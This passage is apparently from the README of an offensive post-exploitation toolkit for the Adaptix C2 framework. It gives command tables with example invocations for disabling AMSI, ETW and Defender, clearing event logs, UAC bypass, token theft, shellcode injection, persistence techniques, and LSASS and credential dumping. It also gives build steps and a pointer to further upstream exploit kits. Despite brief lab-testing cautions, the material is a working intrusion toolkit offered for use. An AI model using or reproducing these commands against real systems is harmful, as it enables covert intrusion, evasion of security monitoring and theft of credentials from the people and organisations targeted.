| `bof-wam-accounts` | `bof-wam-accounts` | Microsoft Web Account Manager accounts for the current user; no tokens requested |
| `bof-certstore-loot` | `bof-certstore-loot all` | Certificates with private keys: provider, container and exportability only; no key export |

### Privilege / evasion

| Command | Example | Notes |
|---|---|---|
| `bof-tokenpriv` | `bof-tokenpriv SeDebugPrivilege` | List privileges or enable one |
| `bof-uacstatus` | `bof-uacstatus` | UAC registry settings |
| `bof-privkit` | `bof-privkit` | Token, UAC, autologon and writable unquoted-service-path triage |
| `bof-unhook` | `bof-unhook` | Restore ntdll executable sections from disk |
| `bof-etwpatch` | `bof-etwpatch` | Patch `ntdll!EtwEventWrite` |
| `bof-amsipatch` | `bof-amsipatch` | Patch `amsi!AmsiScanBuffer` in memory (3-byte inline patch) |
| `bof-amsi-hwbp` | `bof-amsi-hwbp` / `bof-amsi-hwbp off` | AMSI bypass via per-thread `Dr0`-`Dr3` execution breakpoint + persistent VEH; leaves `amsi.dll` bytes untouched |
| `bof-hidefile` | `bof-hidefile C:\Temp\x.exe` | Hidden + system attributes |
| `bof-cleareventlog` | `bof-cleareventlog` | Clear Application/System/Security |
| `bof-add-exclusion` | `bof-add-exclusion C:\Temp` | Defender path exclusion (admin) |
| `bof-wdtoggle` | `bof-wdtoggle off 60` | Toggle Defender real-time monitoring via `MSFT_MpPreference::Set` |
| `bof-enumexclusions` | `bof-enumexclusions` | List all Defender exclusions |
| `bof-delexclusion` | `bof-delexclusion paths C:\Temp` | Remove an exclusion |
| `bof-enableefs` | `bof-enableefs` | Start the EFS service |
| `bof-blindeventlog` | `bof-blindeventlog suspend` | Suspend/resume EventLog threads |
| `bof-dllhijack` | `bof-dllhijack all` | Unquoted service paths and writable service/AppInit dirs |
| `bof-maketoken` | `bof-maketoken alice Passw0rd! CORP` | `LogonUser` + `ImpersonateLoggedOnUser` |
| `bof-stealtoken` | `bof-stealtoken 1234` | Duplicate and impersonate another process token |
| `bof-reverttoken` | `bof-reverttoken` | Drop thread impersonation |
| `bof-listimpersonation` | `bof-listimpersonation` | Thread impersonation vs. process primary token |
| `bof-getsystem-svc` | `bof-getsystem-svc bof_getsystem 30 spoolss` | Pipe server with optional SpoolSS self-coercion |
| `bof-elevate-trusted` | `bof-elevate-trusted cmd.exe /c whoami /priv` | Launch a process with the TrustedInstaller service token |
| `bof-ppidspoof` | `bof-ppidspoof 1234 C:\Windows\System32\cmd.exe` | Spawn with `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS` |
| `bof-parentless` | `bof-parentless C:\Windows\System32\cmd.exe /c whoami` | Spawn with a disposable parent, then orphan the payload |
| `bof-blockdlls` | `bof-blockdlls C:\Windows\System32\cmd.exe` | Child loads only Microsoft-signed DLLs |
| `bof-acldeny` | `bof-acldeny file C:\Windows\Temp\payload.exe` | Deny read/execute ACE on a file or registry key |
| `bof-timestomp` | `bof-timestomp C:\Windows\Temp\payload.exe "2024-01-01 12:00:00"` | Overwrite user-visible timestamps (`copy <src>` supported) |
| `bof-schtaskshide` | `bof-schtaskshide \Microsoft\Windows\MyTask` | Deny Users read on a task; `restore` to undo |
| `bof-threadhide` | `bof-threadhide` | `NtSetInformationThread(ThreadHideFromDebugger)` |
| `bof-uacbypass` | `bof-uacbypass "cmd.exe /c whoami" fodhelper` | HKCU `ms-settings` auto-elevation (`fodhelper`/`computerdefaults`) |
| `bof-printspoofer` | `bof-printspoofer "cmd.exe /c whoami"` | SpoolSS coercion + named-pipe SYSTEM impersonation |
| `bof-patchwow64` | `bof-patchwow64 1234` | Restore `wow64cpu.dll` executable sections from the on-disk image |
| `bof-handlestrip` | `bof-handlestrip` | Close foreign `PROCESS_VM_READ` handles into this process |
| `bof-aclprotect` | `bof-aclprotect protect` | Set a SYSTEM-only process DACL (`restore` for NULL DACL) |
| `bof-serviceperms` | `bof-serviceperms Spooler` | Writable service binary/dir and `SERVICE_CHANGE_CONFIG` rights |
| `bof-unquotedpaths` | `bof-unquotedpaths` | Per-gap writable directory check for unquoted service paths |
| `bof-tokenimpersonate` | `bof-tokenimpersonate 1234 "cmd.exe /c whoami" 0` | Impersonate a process token and optionally start a child (`primary=1`) |
| `bof-namedpipeimpersonate` | `bof-namedpipeimpersonate mypipe 30000` | Wait for a pipe client, impersonate it and report its identity |
| `bof-pplkill` | `bof-pplkill 1234` | Report protection and terminate when allowed; PPL targets are refused, no BYOVD |
| `bof-patchntdll` | `bof-patchntdll NtCreateFile,NtOpenProcess` | Restore hooked syscall stubs from the on-disk ntdll |
| `bof-evtxpatch` | `bof-evtxpatch 0 0x12345 I_UNDERSTAND` | Detection by default; guided single-byte `ret` patch in `wevtsvc.dll` |
| `bof-stomp-pe` | `bof-stomp-pe payload.dll` | Zero a loaded module's DOS/PE header to defeat header-walking scanners |
| `bof-etwti-patch` | `bof-etwti-patch` / `bof-etwti-patch status` | Stub `EtwEventWriteFull/Ex/String/Transfer` and `NtTraceEvent` with `xor eax,eax; ret` |
| `bof-amsi-contextpatch` | `bof-amsi-contextpatch` / `bof-amsi-contextpatch scan` | Heap-walk AMSI contexts and clear the `AMSI` signature; no code bytes modified |
| `bof-dnsserver-log-disable` | `bof-dnsserver-log-disable` / `bof-dnsserver-log-disable status` | Set DNS Server `LogLevel=0` and disable `Microsoft-Windows-DNSServer*` event channels (restart required) |
| `bof-syscall-resolve` | `bof-syscall-resolve NtOpenProcess,NtCreateThreadEx` | Resolve SSNs from the in-memory ntdll export table with Halo/Tartarus neighbor fallback and find `syscall;ret` |
| `bof-indirect-syscall-exec` | `bof-indirect-syscall-exec 1234 C:\temp\payload.bin` | Remote injection through indirect syscall thunks; RW->RX, no `CreateRemoteThread` |
| `bof-timer-obf` | `bof-timer-obf C:\temp\payload.bin 5 0` | Mask/restore only the staged payload buffer via timer-queue callbacks; not live Beacon memory |
| `bof-sleepmask-check` | `bof-sleepmask-check` | Timer-queue API/self-test readiness and last `timer-obf` record |
| `bof-stack-spoof` | `bof-stack-spoof 1234 C:\temp\payload.bin` | Synthetic `BaseThreadInitThunk`/`RtlUserThreadStart` frames + `jmp [rbx]` gadget; refuses CET shadow stack |
| `bof-threadless-inject` | `bof-threadless-inject 1234 C:\temp\payload.bin kernel32.dll CreateFileW` | Patch a remote export prologue with a 14-byte absolute jump; runs on next export call, one-way |
| `bof-callback-inject` | `bof-callback-inject C:\temp\payload.bin timer` | Execute shellcode as a timer (`timer`) or `EnumWindows` callback; respects CFG/ACG limits |
| `bof-cfg-bypass` | `bof-cfg-bypass 0x1f0000` | Inspect CFG/XFG/ACG and mark one aligned executable slot valid with `SetProcessValidCallTargets` |
| `bof-image-loadnotif-evade` | `bof-image-loadnotif-evade` / `bof-image-loadnotif-evade status` | Walk `LdrRegisterDllNotification` entries; evade removes all callbacks, status removes only the probe |

### Registry / persistence

| Command | Example | Notes |
|---|---|---|
| `bof-regquery` | `bof-regquery HKLM SOFTWARE\... Run` | Enumerate or query a value |
| `bof-regset` | `bof-regset HKCU Software\Test value data` | Create/set `REG_SZ` |
| `bof-regdelete` | `bof-regdelete HKCU Software\Test value` | Delete value, or empty key |
| `bof-runkey` | `bof-runkey Updater C:\Users\Public\u.exe` | `HKCU\...\Run` persistence |
| `bof-svc-create` | `bof-svc-create Updater C:\Users\Public\u.exe` | Create + start service |
| `bof-svc-delete` | `bof-svc-delete Updater` | Delete service |
| `bof-sc-config` | `bof-sc-config Spooler disabled` | Change a service start type |
| `bof-sc-start` | `bof-sc-start Spooler` | Start a service |
| `bof-sc-stop` | `bof-sc-stop Spooler` | Stop a service |
| `bof-schtasksenum` | `bof-schtasksenum` | Tasks in all folders, hidden included |
| `bof-schtasksquery` | `bof-schtasksquery \Microsoft\Windows\Defrag\ScheduledDefrag` | Task state and full XML |
| `bof-schtaskscreate` | `bof-schtaskscreate Updater C:\Windows\System32\cmd.exe /c calc.exe` | Logon-triggered task via XML |
| `bof-schtasksdelete` | `bof-schtasksdelete Updater` | Delete a task |
| `bof-schtasksrun` | `bof-schtasksrun Updater` | Start a task on demand |
| `bof-comhunter` | `bof-comhunter find` | Find hijackable CLSIDs; `add`, `remove`, `treatas` |
| `bof-trustme` | `bof-trustme list` | Trust-provider register/unregister (admin, noisy) |
| `bof-addlocalcert` | `bof-addlocalcert machine CN=AdaptixBOFKit` | Create self-signed cert in `MY` |
| `bof-addfirewallrule` | `bof-addfirewallrule add AdaptixC2 443 tcp allow` | Add/remove/list firewall rules |
| `bof-lnkgenerator` | `bof-lnkgenerator C:\Users\Public\Update.lnk C:\Windows\System32\cmd.exe /c calc.exe` | Create a `.lnk` shortcut |
| `bof-startup-lnk` | `bof-startup-lnk C:\Users\Public\p.exe "" Updater.lnk user` | Write a startup-folder shortcut for logon persistence |
| `bof-wmisubscription` | `bof-wmisubscription Updater "cmd.exe /c calc.exe"` | Permanent WMI filter/consumer/binding (remove supported) |
| `bof-ifeo` | `bof-ifeo sethc.exe "C:\Windows\System32\cmd.exe"` | Image File Execution Options debugger hijack (`remove`) |
| `bof-ghost-task` | `bof-ghost-task Updater C:\Windows\System32\cmd.exe /c calc.exe` | Register a task, then deny Users read/execute |
| `bof-printmonitor` | `bof-printmonitor AcmeMon C:\Windows\Temp\acmemon.dll` | Register a Spooler monitor DLL and restart Spooler |
| `bof-bitsjob` | `bof-bitsjob "C:\Windows\Temp\p.exe" "Windows Update" 0` | BITS job with `SetNotifyCmdLine`; `remove=1` cancels matching jobs |
| `bof-netshpersistence` | `bof-netshpersistence C:\Windows\Temp\h.dll bof 0` | Helper DLL under `HKLM\SOFTWARE\Microsoft\NetSh` |
| `bof-appinit` | `bof-appinit C:\Windows\Temp\h.dll 0` | `AppInit_DLLs` plus `LoadAppInit_DLLs=1`, `RequireSignedAppInit_DLLs=0` |

### Post-exploitation / utility

| Command | Example | Notes |
|---|---|---|
| `bof-inject` | `bof-inject 1234 C:\Temp\payload.bin` | Read raw shellcode and remote-inject |
| `bof-hashfile` | `bof-hashfile C:\Windows\System32\ntdll.dll -a sha256` | MD5/SHA1/SHA256 via BCrypt |
| `bof-download` | `bof-download C:\Temp\out.txt` | Queue through Adaptix downloads |
| `bof-screenshot` | `bof-screenshot C:\Temp\screen.bmp` | Desktop capture to 32-bit BMP |
| `bof-enumfiles` | `bof-enumfiles C:\Users *.txt password` | Recursive name/content search |
| `bof-executesession` | `bof-executesession 2 C:\Windows\System32\cmd.exe` | Launch in another session via WTS token |
| `bof-injectapc` | `bof-injectapc 1234 C:\Windows\Temp\payload.bin` | Queue-user-APC shellcode injection |
| `bof-injectthread` | `bof-injectthread 1234 C:\Windows\Temp\payload.bin` | Remote injection through `NtCreateThreadEx` |
| `bof-earlybird` | `bof-earlybird C:\Windows\System32\notepad.exe C:\Windows\Temp\payload.bin` | APC injection into a suspended process before entry (executable path, not a PID) |
| `bof-ghostwrite` | `bof-ghostwrite 1234 C:\Windows\Temp\payload.bin` | Section-backed injection without `WriteProcessMemory` |
| `bof-selfdelete` | `bof-selfdelete reboot` | Reboot/helper-based removal of the agent image |
| `bof-prefetchdel` | `bof-prefetchdel mimikatz.exe` | Delete matching Prefetch entries |
| `bof-clearmplog` | `bof-clearmplog all` | Clear Defender Operational/WHC event logs |
| `bof-pebwalk` | `bof-pebwalk 1234 all 0` | PEB image, command line, environment names and module list (values with `reveal=1`) |
| `bof-pipeexec` | `bof-pipeexec mypipe "cmd.exe /c whoami" 60000` | Impersonate a pipe client and run a command with its token |
| `bof-syscallstub` | `bof-syscallstub "" 1` | Resolve SSNs from clean ntdll and emit or install direct syscall stubs |

---

## Coverage

The kit covers all **285** `bofs.md` catalog rows. The short version:

- **Native (163 rows):** recon, networking, account/AD enumeration, LDAP,
  registry, services, scheduled tasks, VSS, ADCS, WFP, handle introspection,
  credential-manager, DPAPI secret, certificate, clipboard,
  Kerberos ticket/key, injection, hashing, Defender, event log and file
  utilities, COM/trust-provider persistence, firewall rules and shortcuts,
  token manipulation, lateral execution, process injection, timestomping,
  ACL editing, gMSA/RBCD/shadow-credential writes, WMI subscriptions, IFEO,
  print monitors, WOW64 patching, handle stripping, process ACLs, TGT
  delegation, Chrome v20 app-bound decryption, service-path auditing,
  token/pipe impersonation, BITS/netsh/AppInit persistence and syscall stubs.
- **Partially native (41 rows):** `Kerberoast`, `DllEnvHijacking`, `EnumWSC`,
  `EnumSecProducts`, `SafeHarbor`, `SilenceSysmon`, `GeoLocation_BOF`,
  `ExecuteCrossSession`, `TrustMeBOF`, WinRM, GPO secret decryption
  fallbacks, browser credential/history readers, keylogging, LDAP/OSEP
  suites, DCSync rights, LSA secrets, DPAPI masterkeys, UAC/SpoolSS
  coercion, jump-list targets and handle stripping.
- **Upstream (81 rows):** LSASS dumping suites (nanodump, PPLDump, WerDump,
  GhostKatz), Kerberos/Rubeus ports, DCSync replication, ADCS
  request/exploit chains, CLR hosting, PoolParty and other injection
  families, SQL-BOF, BYOVD, clipboard-history thieves and similar multi-file
  projects.

The 309 objects / 316 commands include 134 additional native BOFs that do not
map to a `bofs.md` row (patch inventory, pipe DACLs, environment/token hunting,
ICMP/RPC/DFS/port sweeps, pass-the-ticket, credential prompts, PPL reporting,
ntdll patching, named-pipe execution, heap/address-space inspection, kernel and
ETW surface mapping, AD ACL/GPO audits and forensic artifact parsing).

For the upstream rows use the **official Adaptix Extension-Kit**, which already
packages and maintains them for Adaptix:

```bash
git clone https://github.com/Adaptix-Framework/Extension-Kit
cd Extension-Kit && make
```

Load `extension-kit.axs` alongside (or instead of) this extension. It covers:

- AD: `adwssearch`, `bof-ldapsearch`, `readlaps`, `DCSync-BOF`, `Kerbeus-BOF`
  (`asktgt`, `asktgs`, `kerberoasting`, `ptt`, `bof-klist`, `tgtdeleg`, …),
  `SQL-BOF`, ADCS, BadTakeover, RelayInformer
- Credentials: `nanodump`, `lsadump`, `hashdump`, `bof-credman`, `cookie-monster`,
  `UnderlayCopy`, `askcreds`, `get-netntlm`
- Elevation: `getsystem`, Potato/PrintSpoofer, UAC bypasses
- Execution: `execute-assembly`, `No-Consolation`
- Injection: `inject-sec`, `inject-poolparty`, `inject-cfg`
- Lateral movement: `psexec`, `smbexec`, `wmiexec`, `winrm`, `scshell`, MSSQL
- Process/Postex: `nanodump`, `pshistory`, `taskhound`, `sauroneye`, `shadow`

Some command names overlap between the two extensions (for example `bof-whoami`,
`bof-env`, `bof-ipconfig`, `bof-klist`). Load one or the other if you want a single
definition per name, or keep both and use the command description to
distinguish them.

### Not implemented here

`BeaconDataPtr`, `BeaconSpawnTemporaryProcess`, `BeaconInjectProcess`,
`BeaconVirtualAlloc*`, and the other APIs in Adaptix's "unsupported" list are
intentionally unused. Where functionality required them (for example
fork-and-run injection or CLR hosting), this pack does not pretend to provide
it.

---

## Writing your own BOF for this pack

1. Add `src/name.c` with a `void go(char *args, int alen)` entry point.
2. Include `beacon.h`, `bofdefs.h`, `helpers.h`.
3. Call Win32 through `DLL$Function` names. Add the declaration to
   `include/bofdefs.h` if it is missing.
4. Parse arguments with `BeaconDataParse` / `BeaconDataExtract` /
   `BeaconDataInt`.
5. Print with `BeaconPrintf(CALLBACK_OUTPUT, ...)`; report failures with
   `bof_error_*` from `errhelp.h` (included by `helpers.h`) instead of a bare
   `failed: <code>` line.
6. Add a command to `AdaptixBOFKit.axs` and register it in a group.

Minimal example:

```c
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

void go(char *args, int alen)
{
    datap p;
    char *who;
    int len = 0;

    if (!args || alen <= 0) return;
    BeaconDataParse(&p, args, alen);
    who = BeaconDataExtract(&p, &len);
    BeaconPrintf(CALLBACK_OUTPUT, "hello %s\n", who ? who : "world");
}
```

```js
var cmd_hello = ax.create_command("bof-hello", "Say hello", "bof-hello world");
cmd_hello.addArgString("who", true, "Name");
cmd_hello.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let params = ax.bof_pack("cstr", [parsed_json["who"]]);
    let path = ax.script_dir() + "_bin/hello." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof "${path}" ${params}`, "BOF: hello");
});
```

---

## Safety notes

- BOFs run synchronously in the Beacon process. Long loops and blocking
  network calls delay every other task. `bof-portscan` uses a 500 ms per-port
  timeout; scan small ranges or expect delays.
- `bof-unhook`, `bof-etwpatch`, `bof-etwti-patch`, `bof-amsipatch`, `bof-amsi-hwbp`,
  `bof-amsi-contextpatch`, `bof-cleareventlog`, `bof-add-exclusion`,
  `bof-blindeventlog`, `bof-svc-create`, `bof-procdump`, `bof-regsave`, `bof-dpapissystem`,
  `bof-inject`, `bof-killprocess` and `bof-executesession` are noisy/high-impact. Test in
  a lab. `bof-amsi-hwbp` is per-thread: it arms threads existing at invocation
  time and leaves a persistent VEH (and executable stub page) in the agent
  process until `bof-amsi-hwbp off` is run; new threads need another run.
- `bof-etwti-patch` and `bof-amsi-contextpatch` alter the live agent process
  for its remaining lifetime (ETW-TI entry points stay stubbed; heap AMSI
  contexts stay disabled). `bof-dnsserver-log-disable` edits HKLM and requires
  a DNS Server service restart to take effect.
- `bof-indirect-syscall-exec`, `bof-stack-spoof`, `bof-threadless-inject` and
  `bof-callback-inject` inject or execute raw shellcode. `bof-stack-spoof`
  refuses when CET user shadow stack is enabled. `bof-threadless-inject` is a
  one-way export-prologue overwrite until process exit. `bof-callback-inject`
  requires a CFG-valid target (or fails) and cannot create RX memory under ACG;
  payload memory is intentionally left resident. `bof-timer-obf` masks only its
  own staged buffer, not live Beacon memory, and `bof-sleepmask-check` only
  probes timer readiness and reports the last run.
- `bof-image-loadnotif-evade` removes third-party DLL load-notification
  callbacks in the current process and does not restore them; list mutation is
  not synchronized with concurrent loader activity. Test in a disposable lab
  process. `bof-cfg-bypass` marks one existing executable 16-byte slot valid
  and does not change page protections.
- Overlapping requests intentionally skipped: `ntdll-unhook-disk` (`bof-unhook`
  restores ntdll executable sections from disk), `pe-headerwipe`
  (`bof-stomp-pe` zeroes loaded PE headers) and `module-overload`
  (`bof-module-stomping` already loads a module, overwrites mapped code and
  executes it).
- `bof-trustme`, `bof-comhunter`, `bof-addlocalcert`, `bof-schtaskscreate`, `bof-addfirewallrule`
  and `bof-lnkgenerator` change system or user state. Record the exact values
  (GUID, task name, rule name, shortcut path) and clean up afterwards.
  `bof-trustme` writes HKLM, is loaded into many processes and should be treated
  as a loud, last-resort persistence test.
- `bof-dacledit`, `bof-shadowcred`, `bof-rbcd`, `bof-wmisubscription`, `bof-ifeo`,
  `bof-ghost-task` and `bof-printmonitor` modify AD or host persistence state.
  Record the object DN, ACE, key, task or monitor name and revert explicitly.
- `bof-lsasecrets`, `bof-dpapimasterkey`, `bof-vaultdump-full` and
  `bof-chromecreds-abe` expose plaintext secrets; treat their output as
  credentials.
- `bof-uacbypass` and `bof-printspoofer` launch processes at a higher integrity
  level; `bof-patchwow64`, `bof-handlestrip` and `bof-aclprotect` change live
  process state and can break the agent or its EDR visibility. Test in a lab
  and prefer `bof-aclprotect restore` / explicit clean-up.
- `bof-vssenum` and `bof-wfpenum` usually need admin; `bof-schtaskscreate`/`delete` need
  write access to the target task folder. `bof-addlocalcert machine` needs admin.
- `bof-evtxsearch` renders up to 200 events per call; large XPath queries can be
  slow inside the agent. Pass the trailing `skip` value to page through newer
  results. `bof-wfpenum` prints 400 filters/sublayers per section by default;
  its trailing `skip` and `max` arguments page or widen the listing.
- `bof-procdump` on LSASS needs an elevated/SYSTEM context and produces a large
  file; `MiniDumpWithFullMemory` is intentionally used.
- `bof-regsave` and `bof-dpapissystem` require administrator/SYSTEM; failures are
  reported by NTSTATUS/Win32 code.
- `bof-ldapsearch`, `bof-addmachineaccount`, `bof-lapsdump`, `bof-klist` and `bof-kerbhash` run
  with the current token; `bof-kerbhash` prints derived keys, treat output as a
  secret.
- `bof-wifi` plaintext key recovery depends on OS version, privileges and the
  profile's `protected` flag.
- `bof-download` buffers the whole file in the agent process (max 128 MB).
- Always build from source and review before running on a target.

---

## License

MIT for the code in this repository. The Adaptix name and BOF API belong to
the Adaptix Framework project. The optional official Extension-Kit is GPLv3
and remains under its own license.
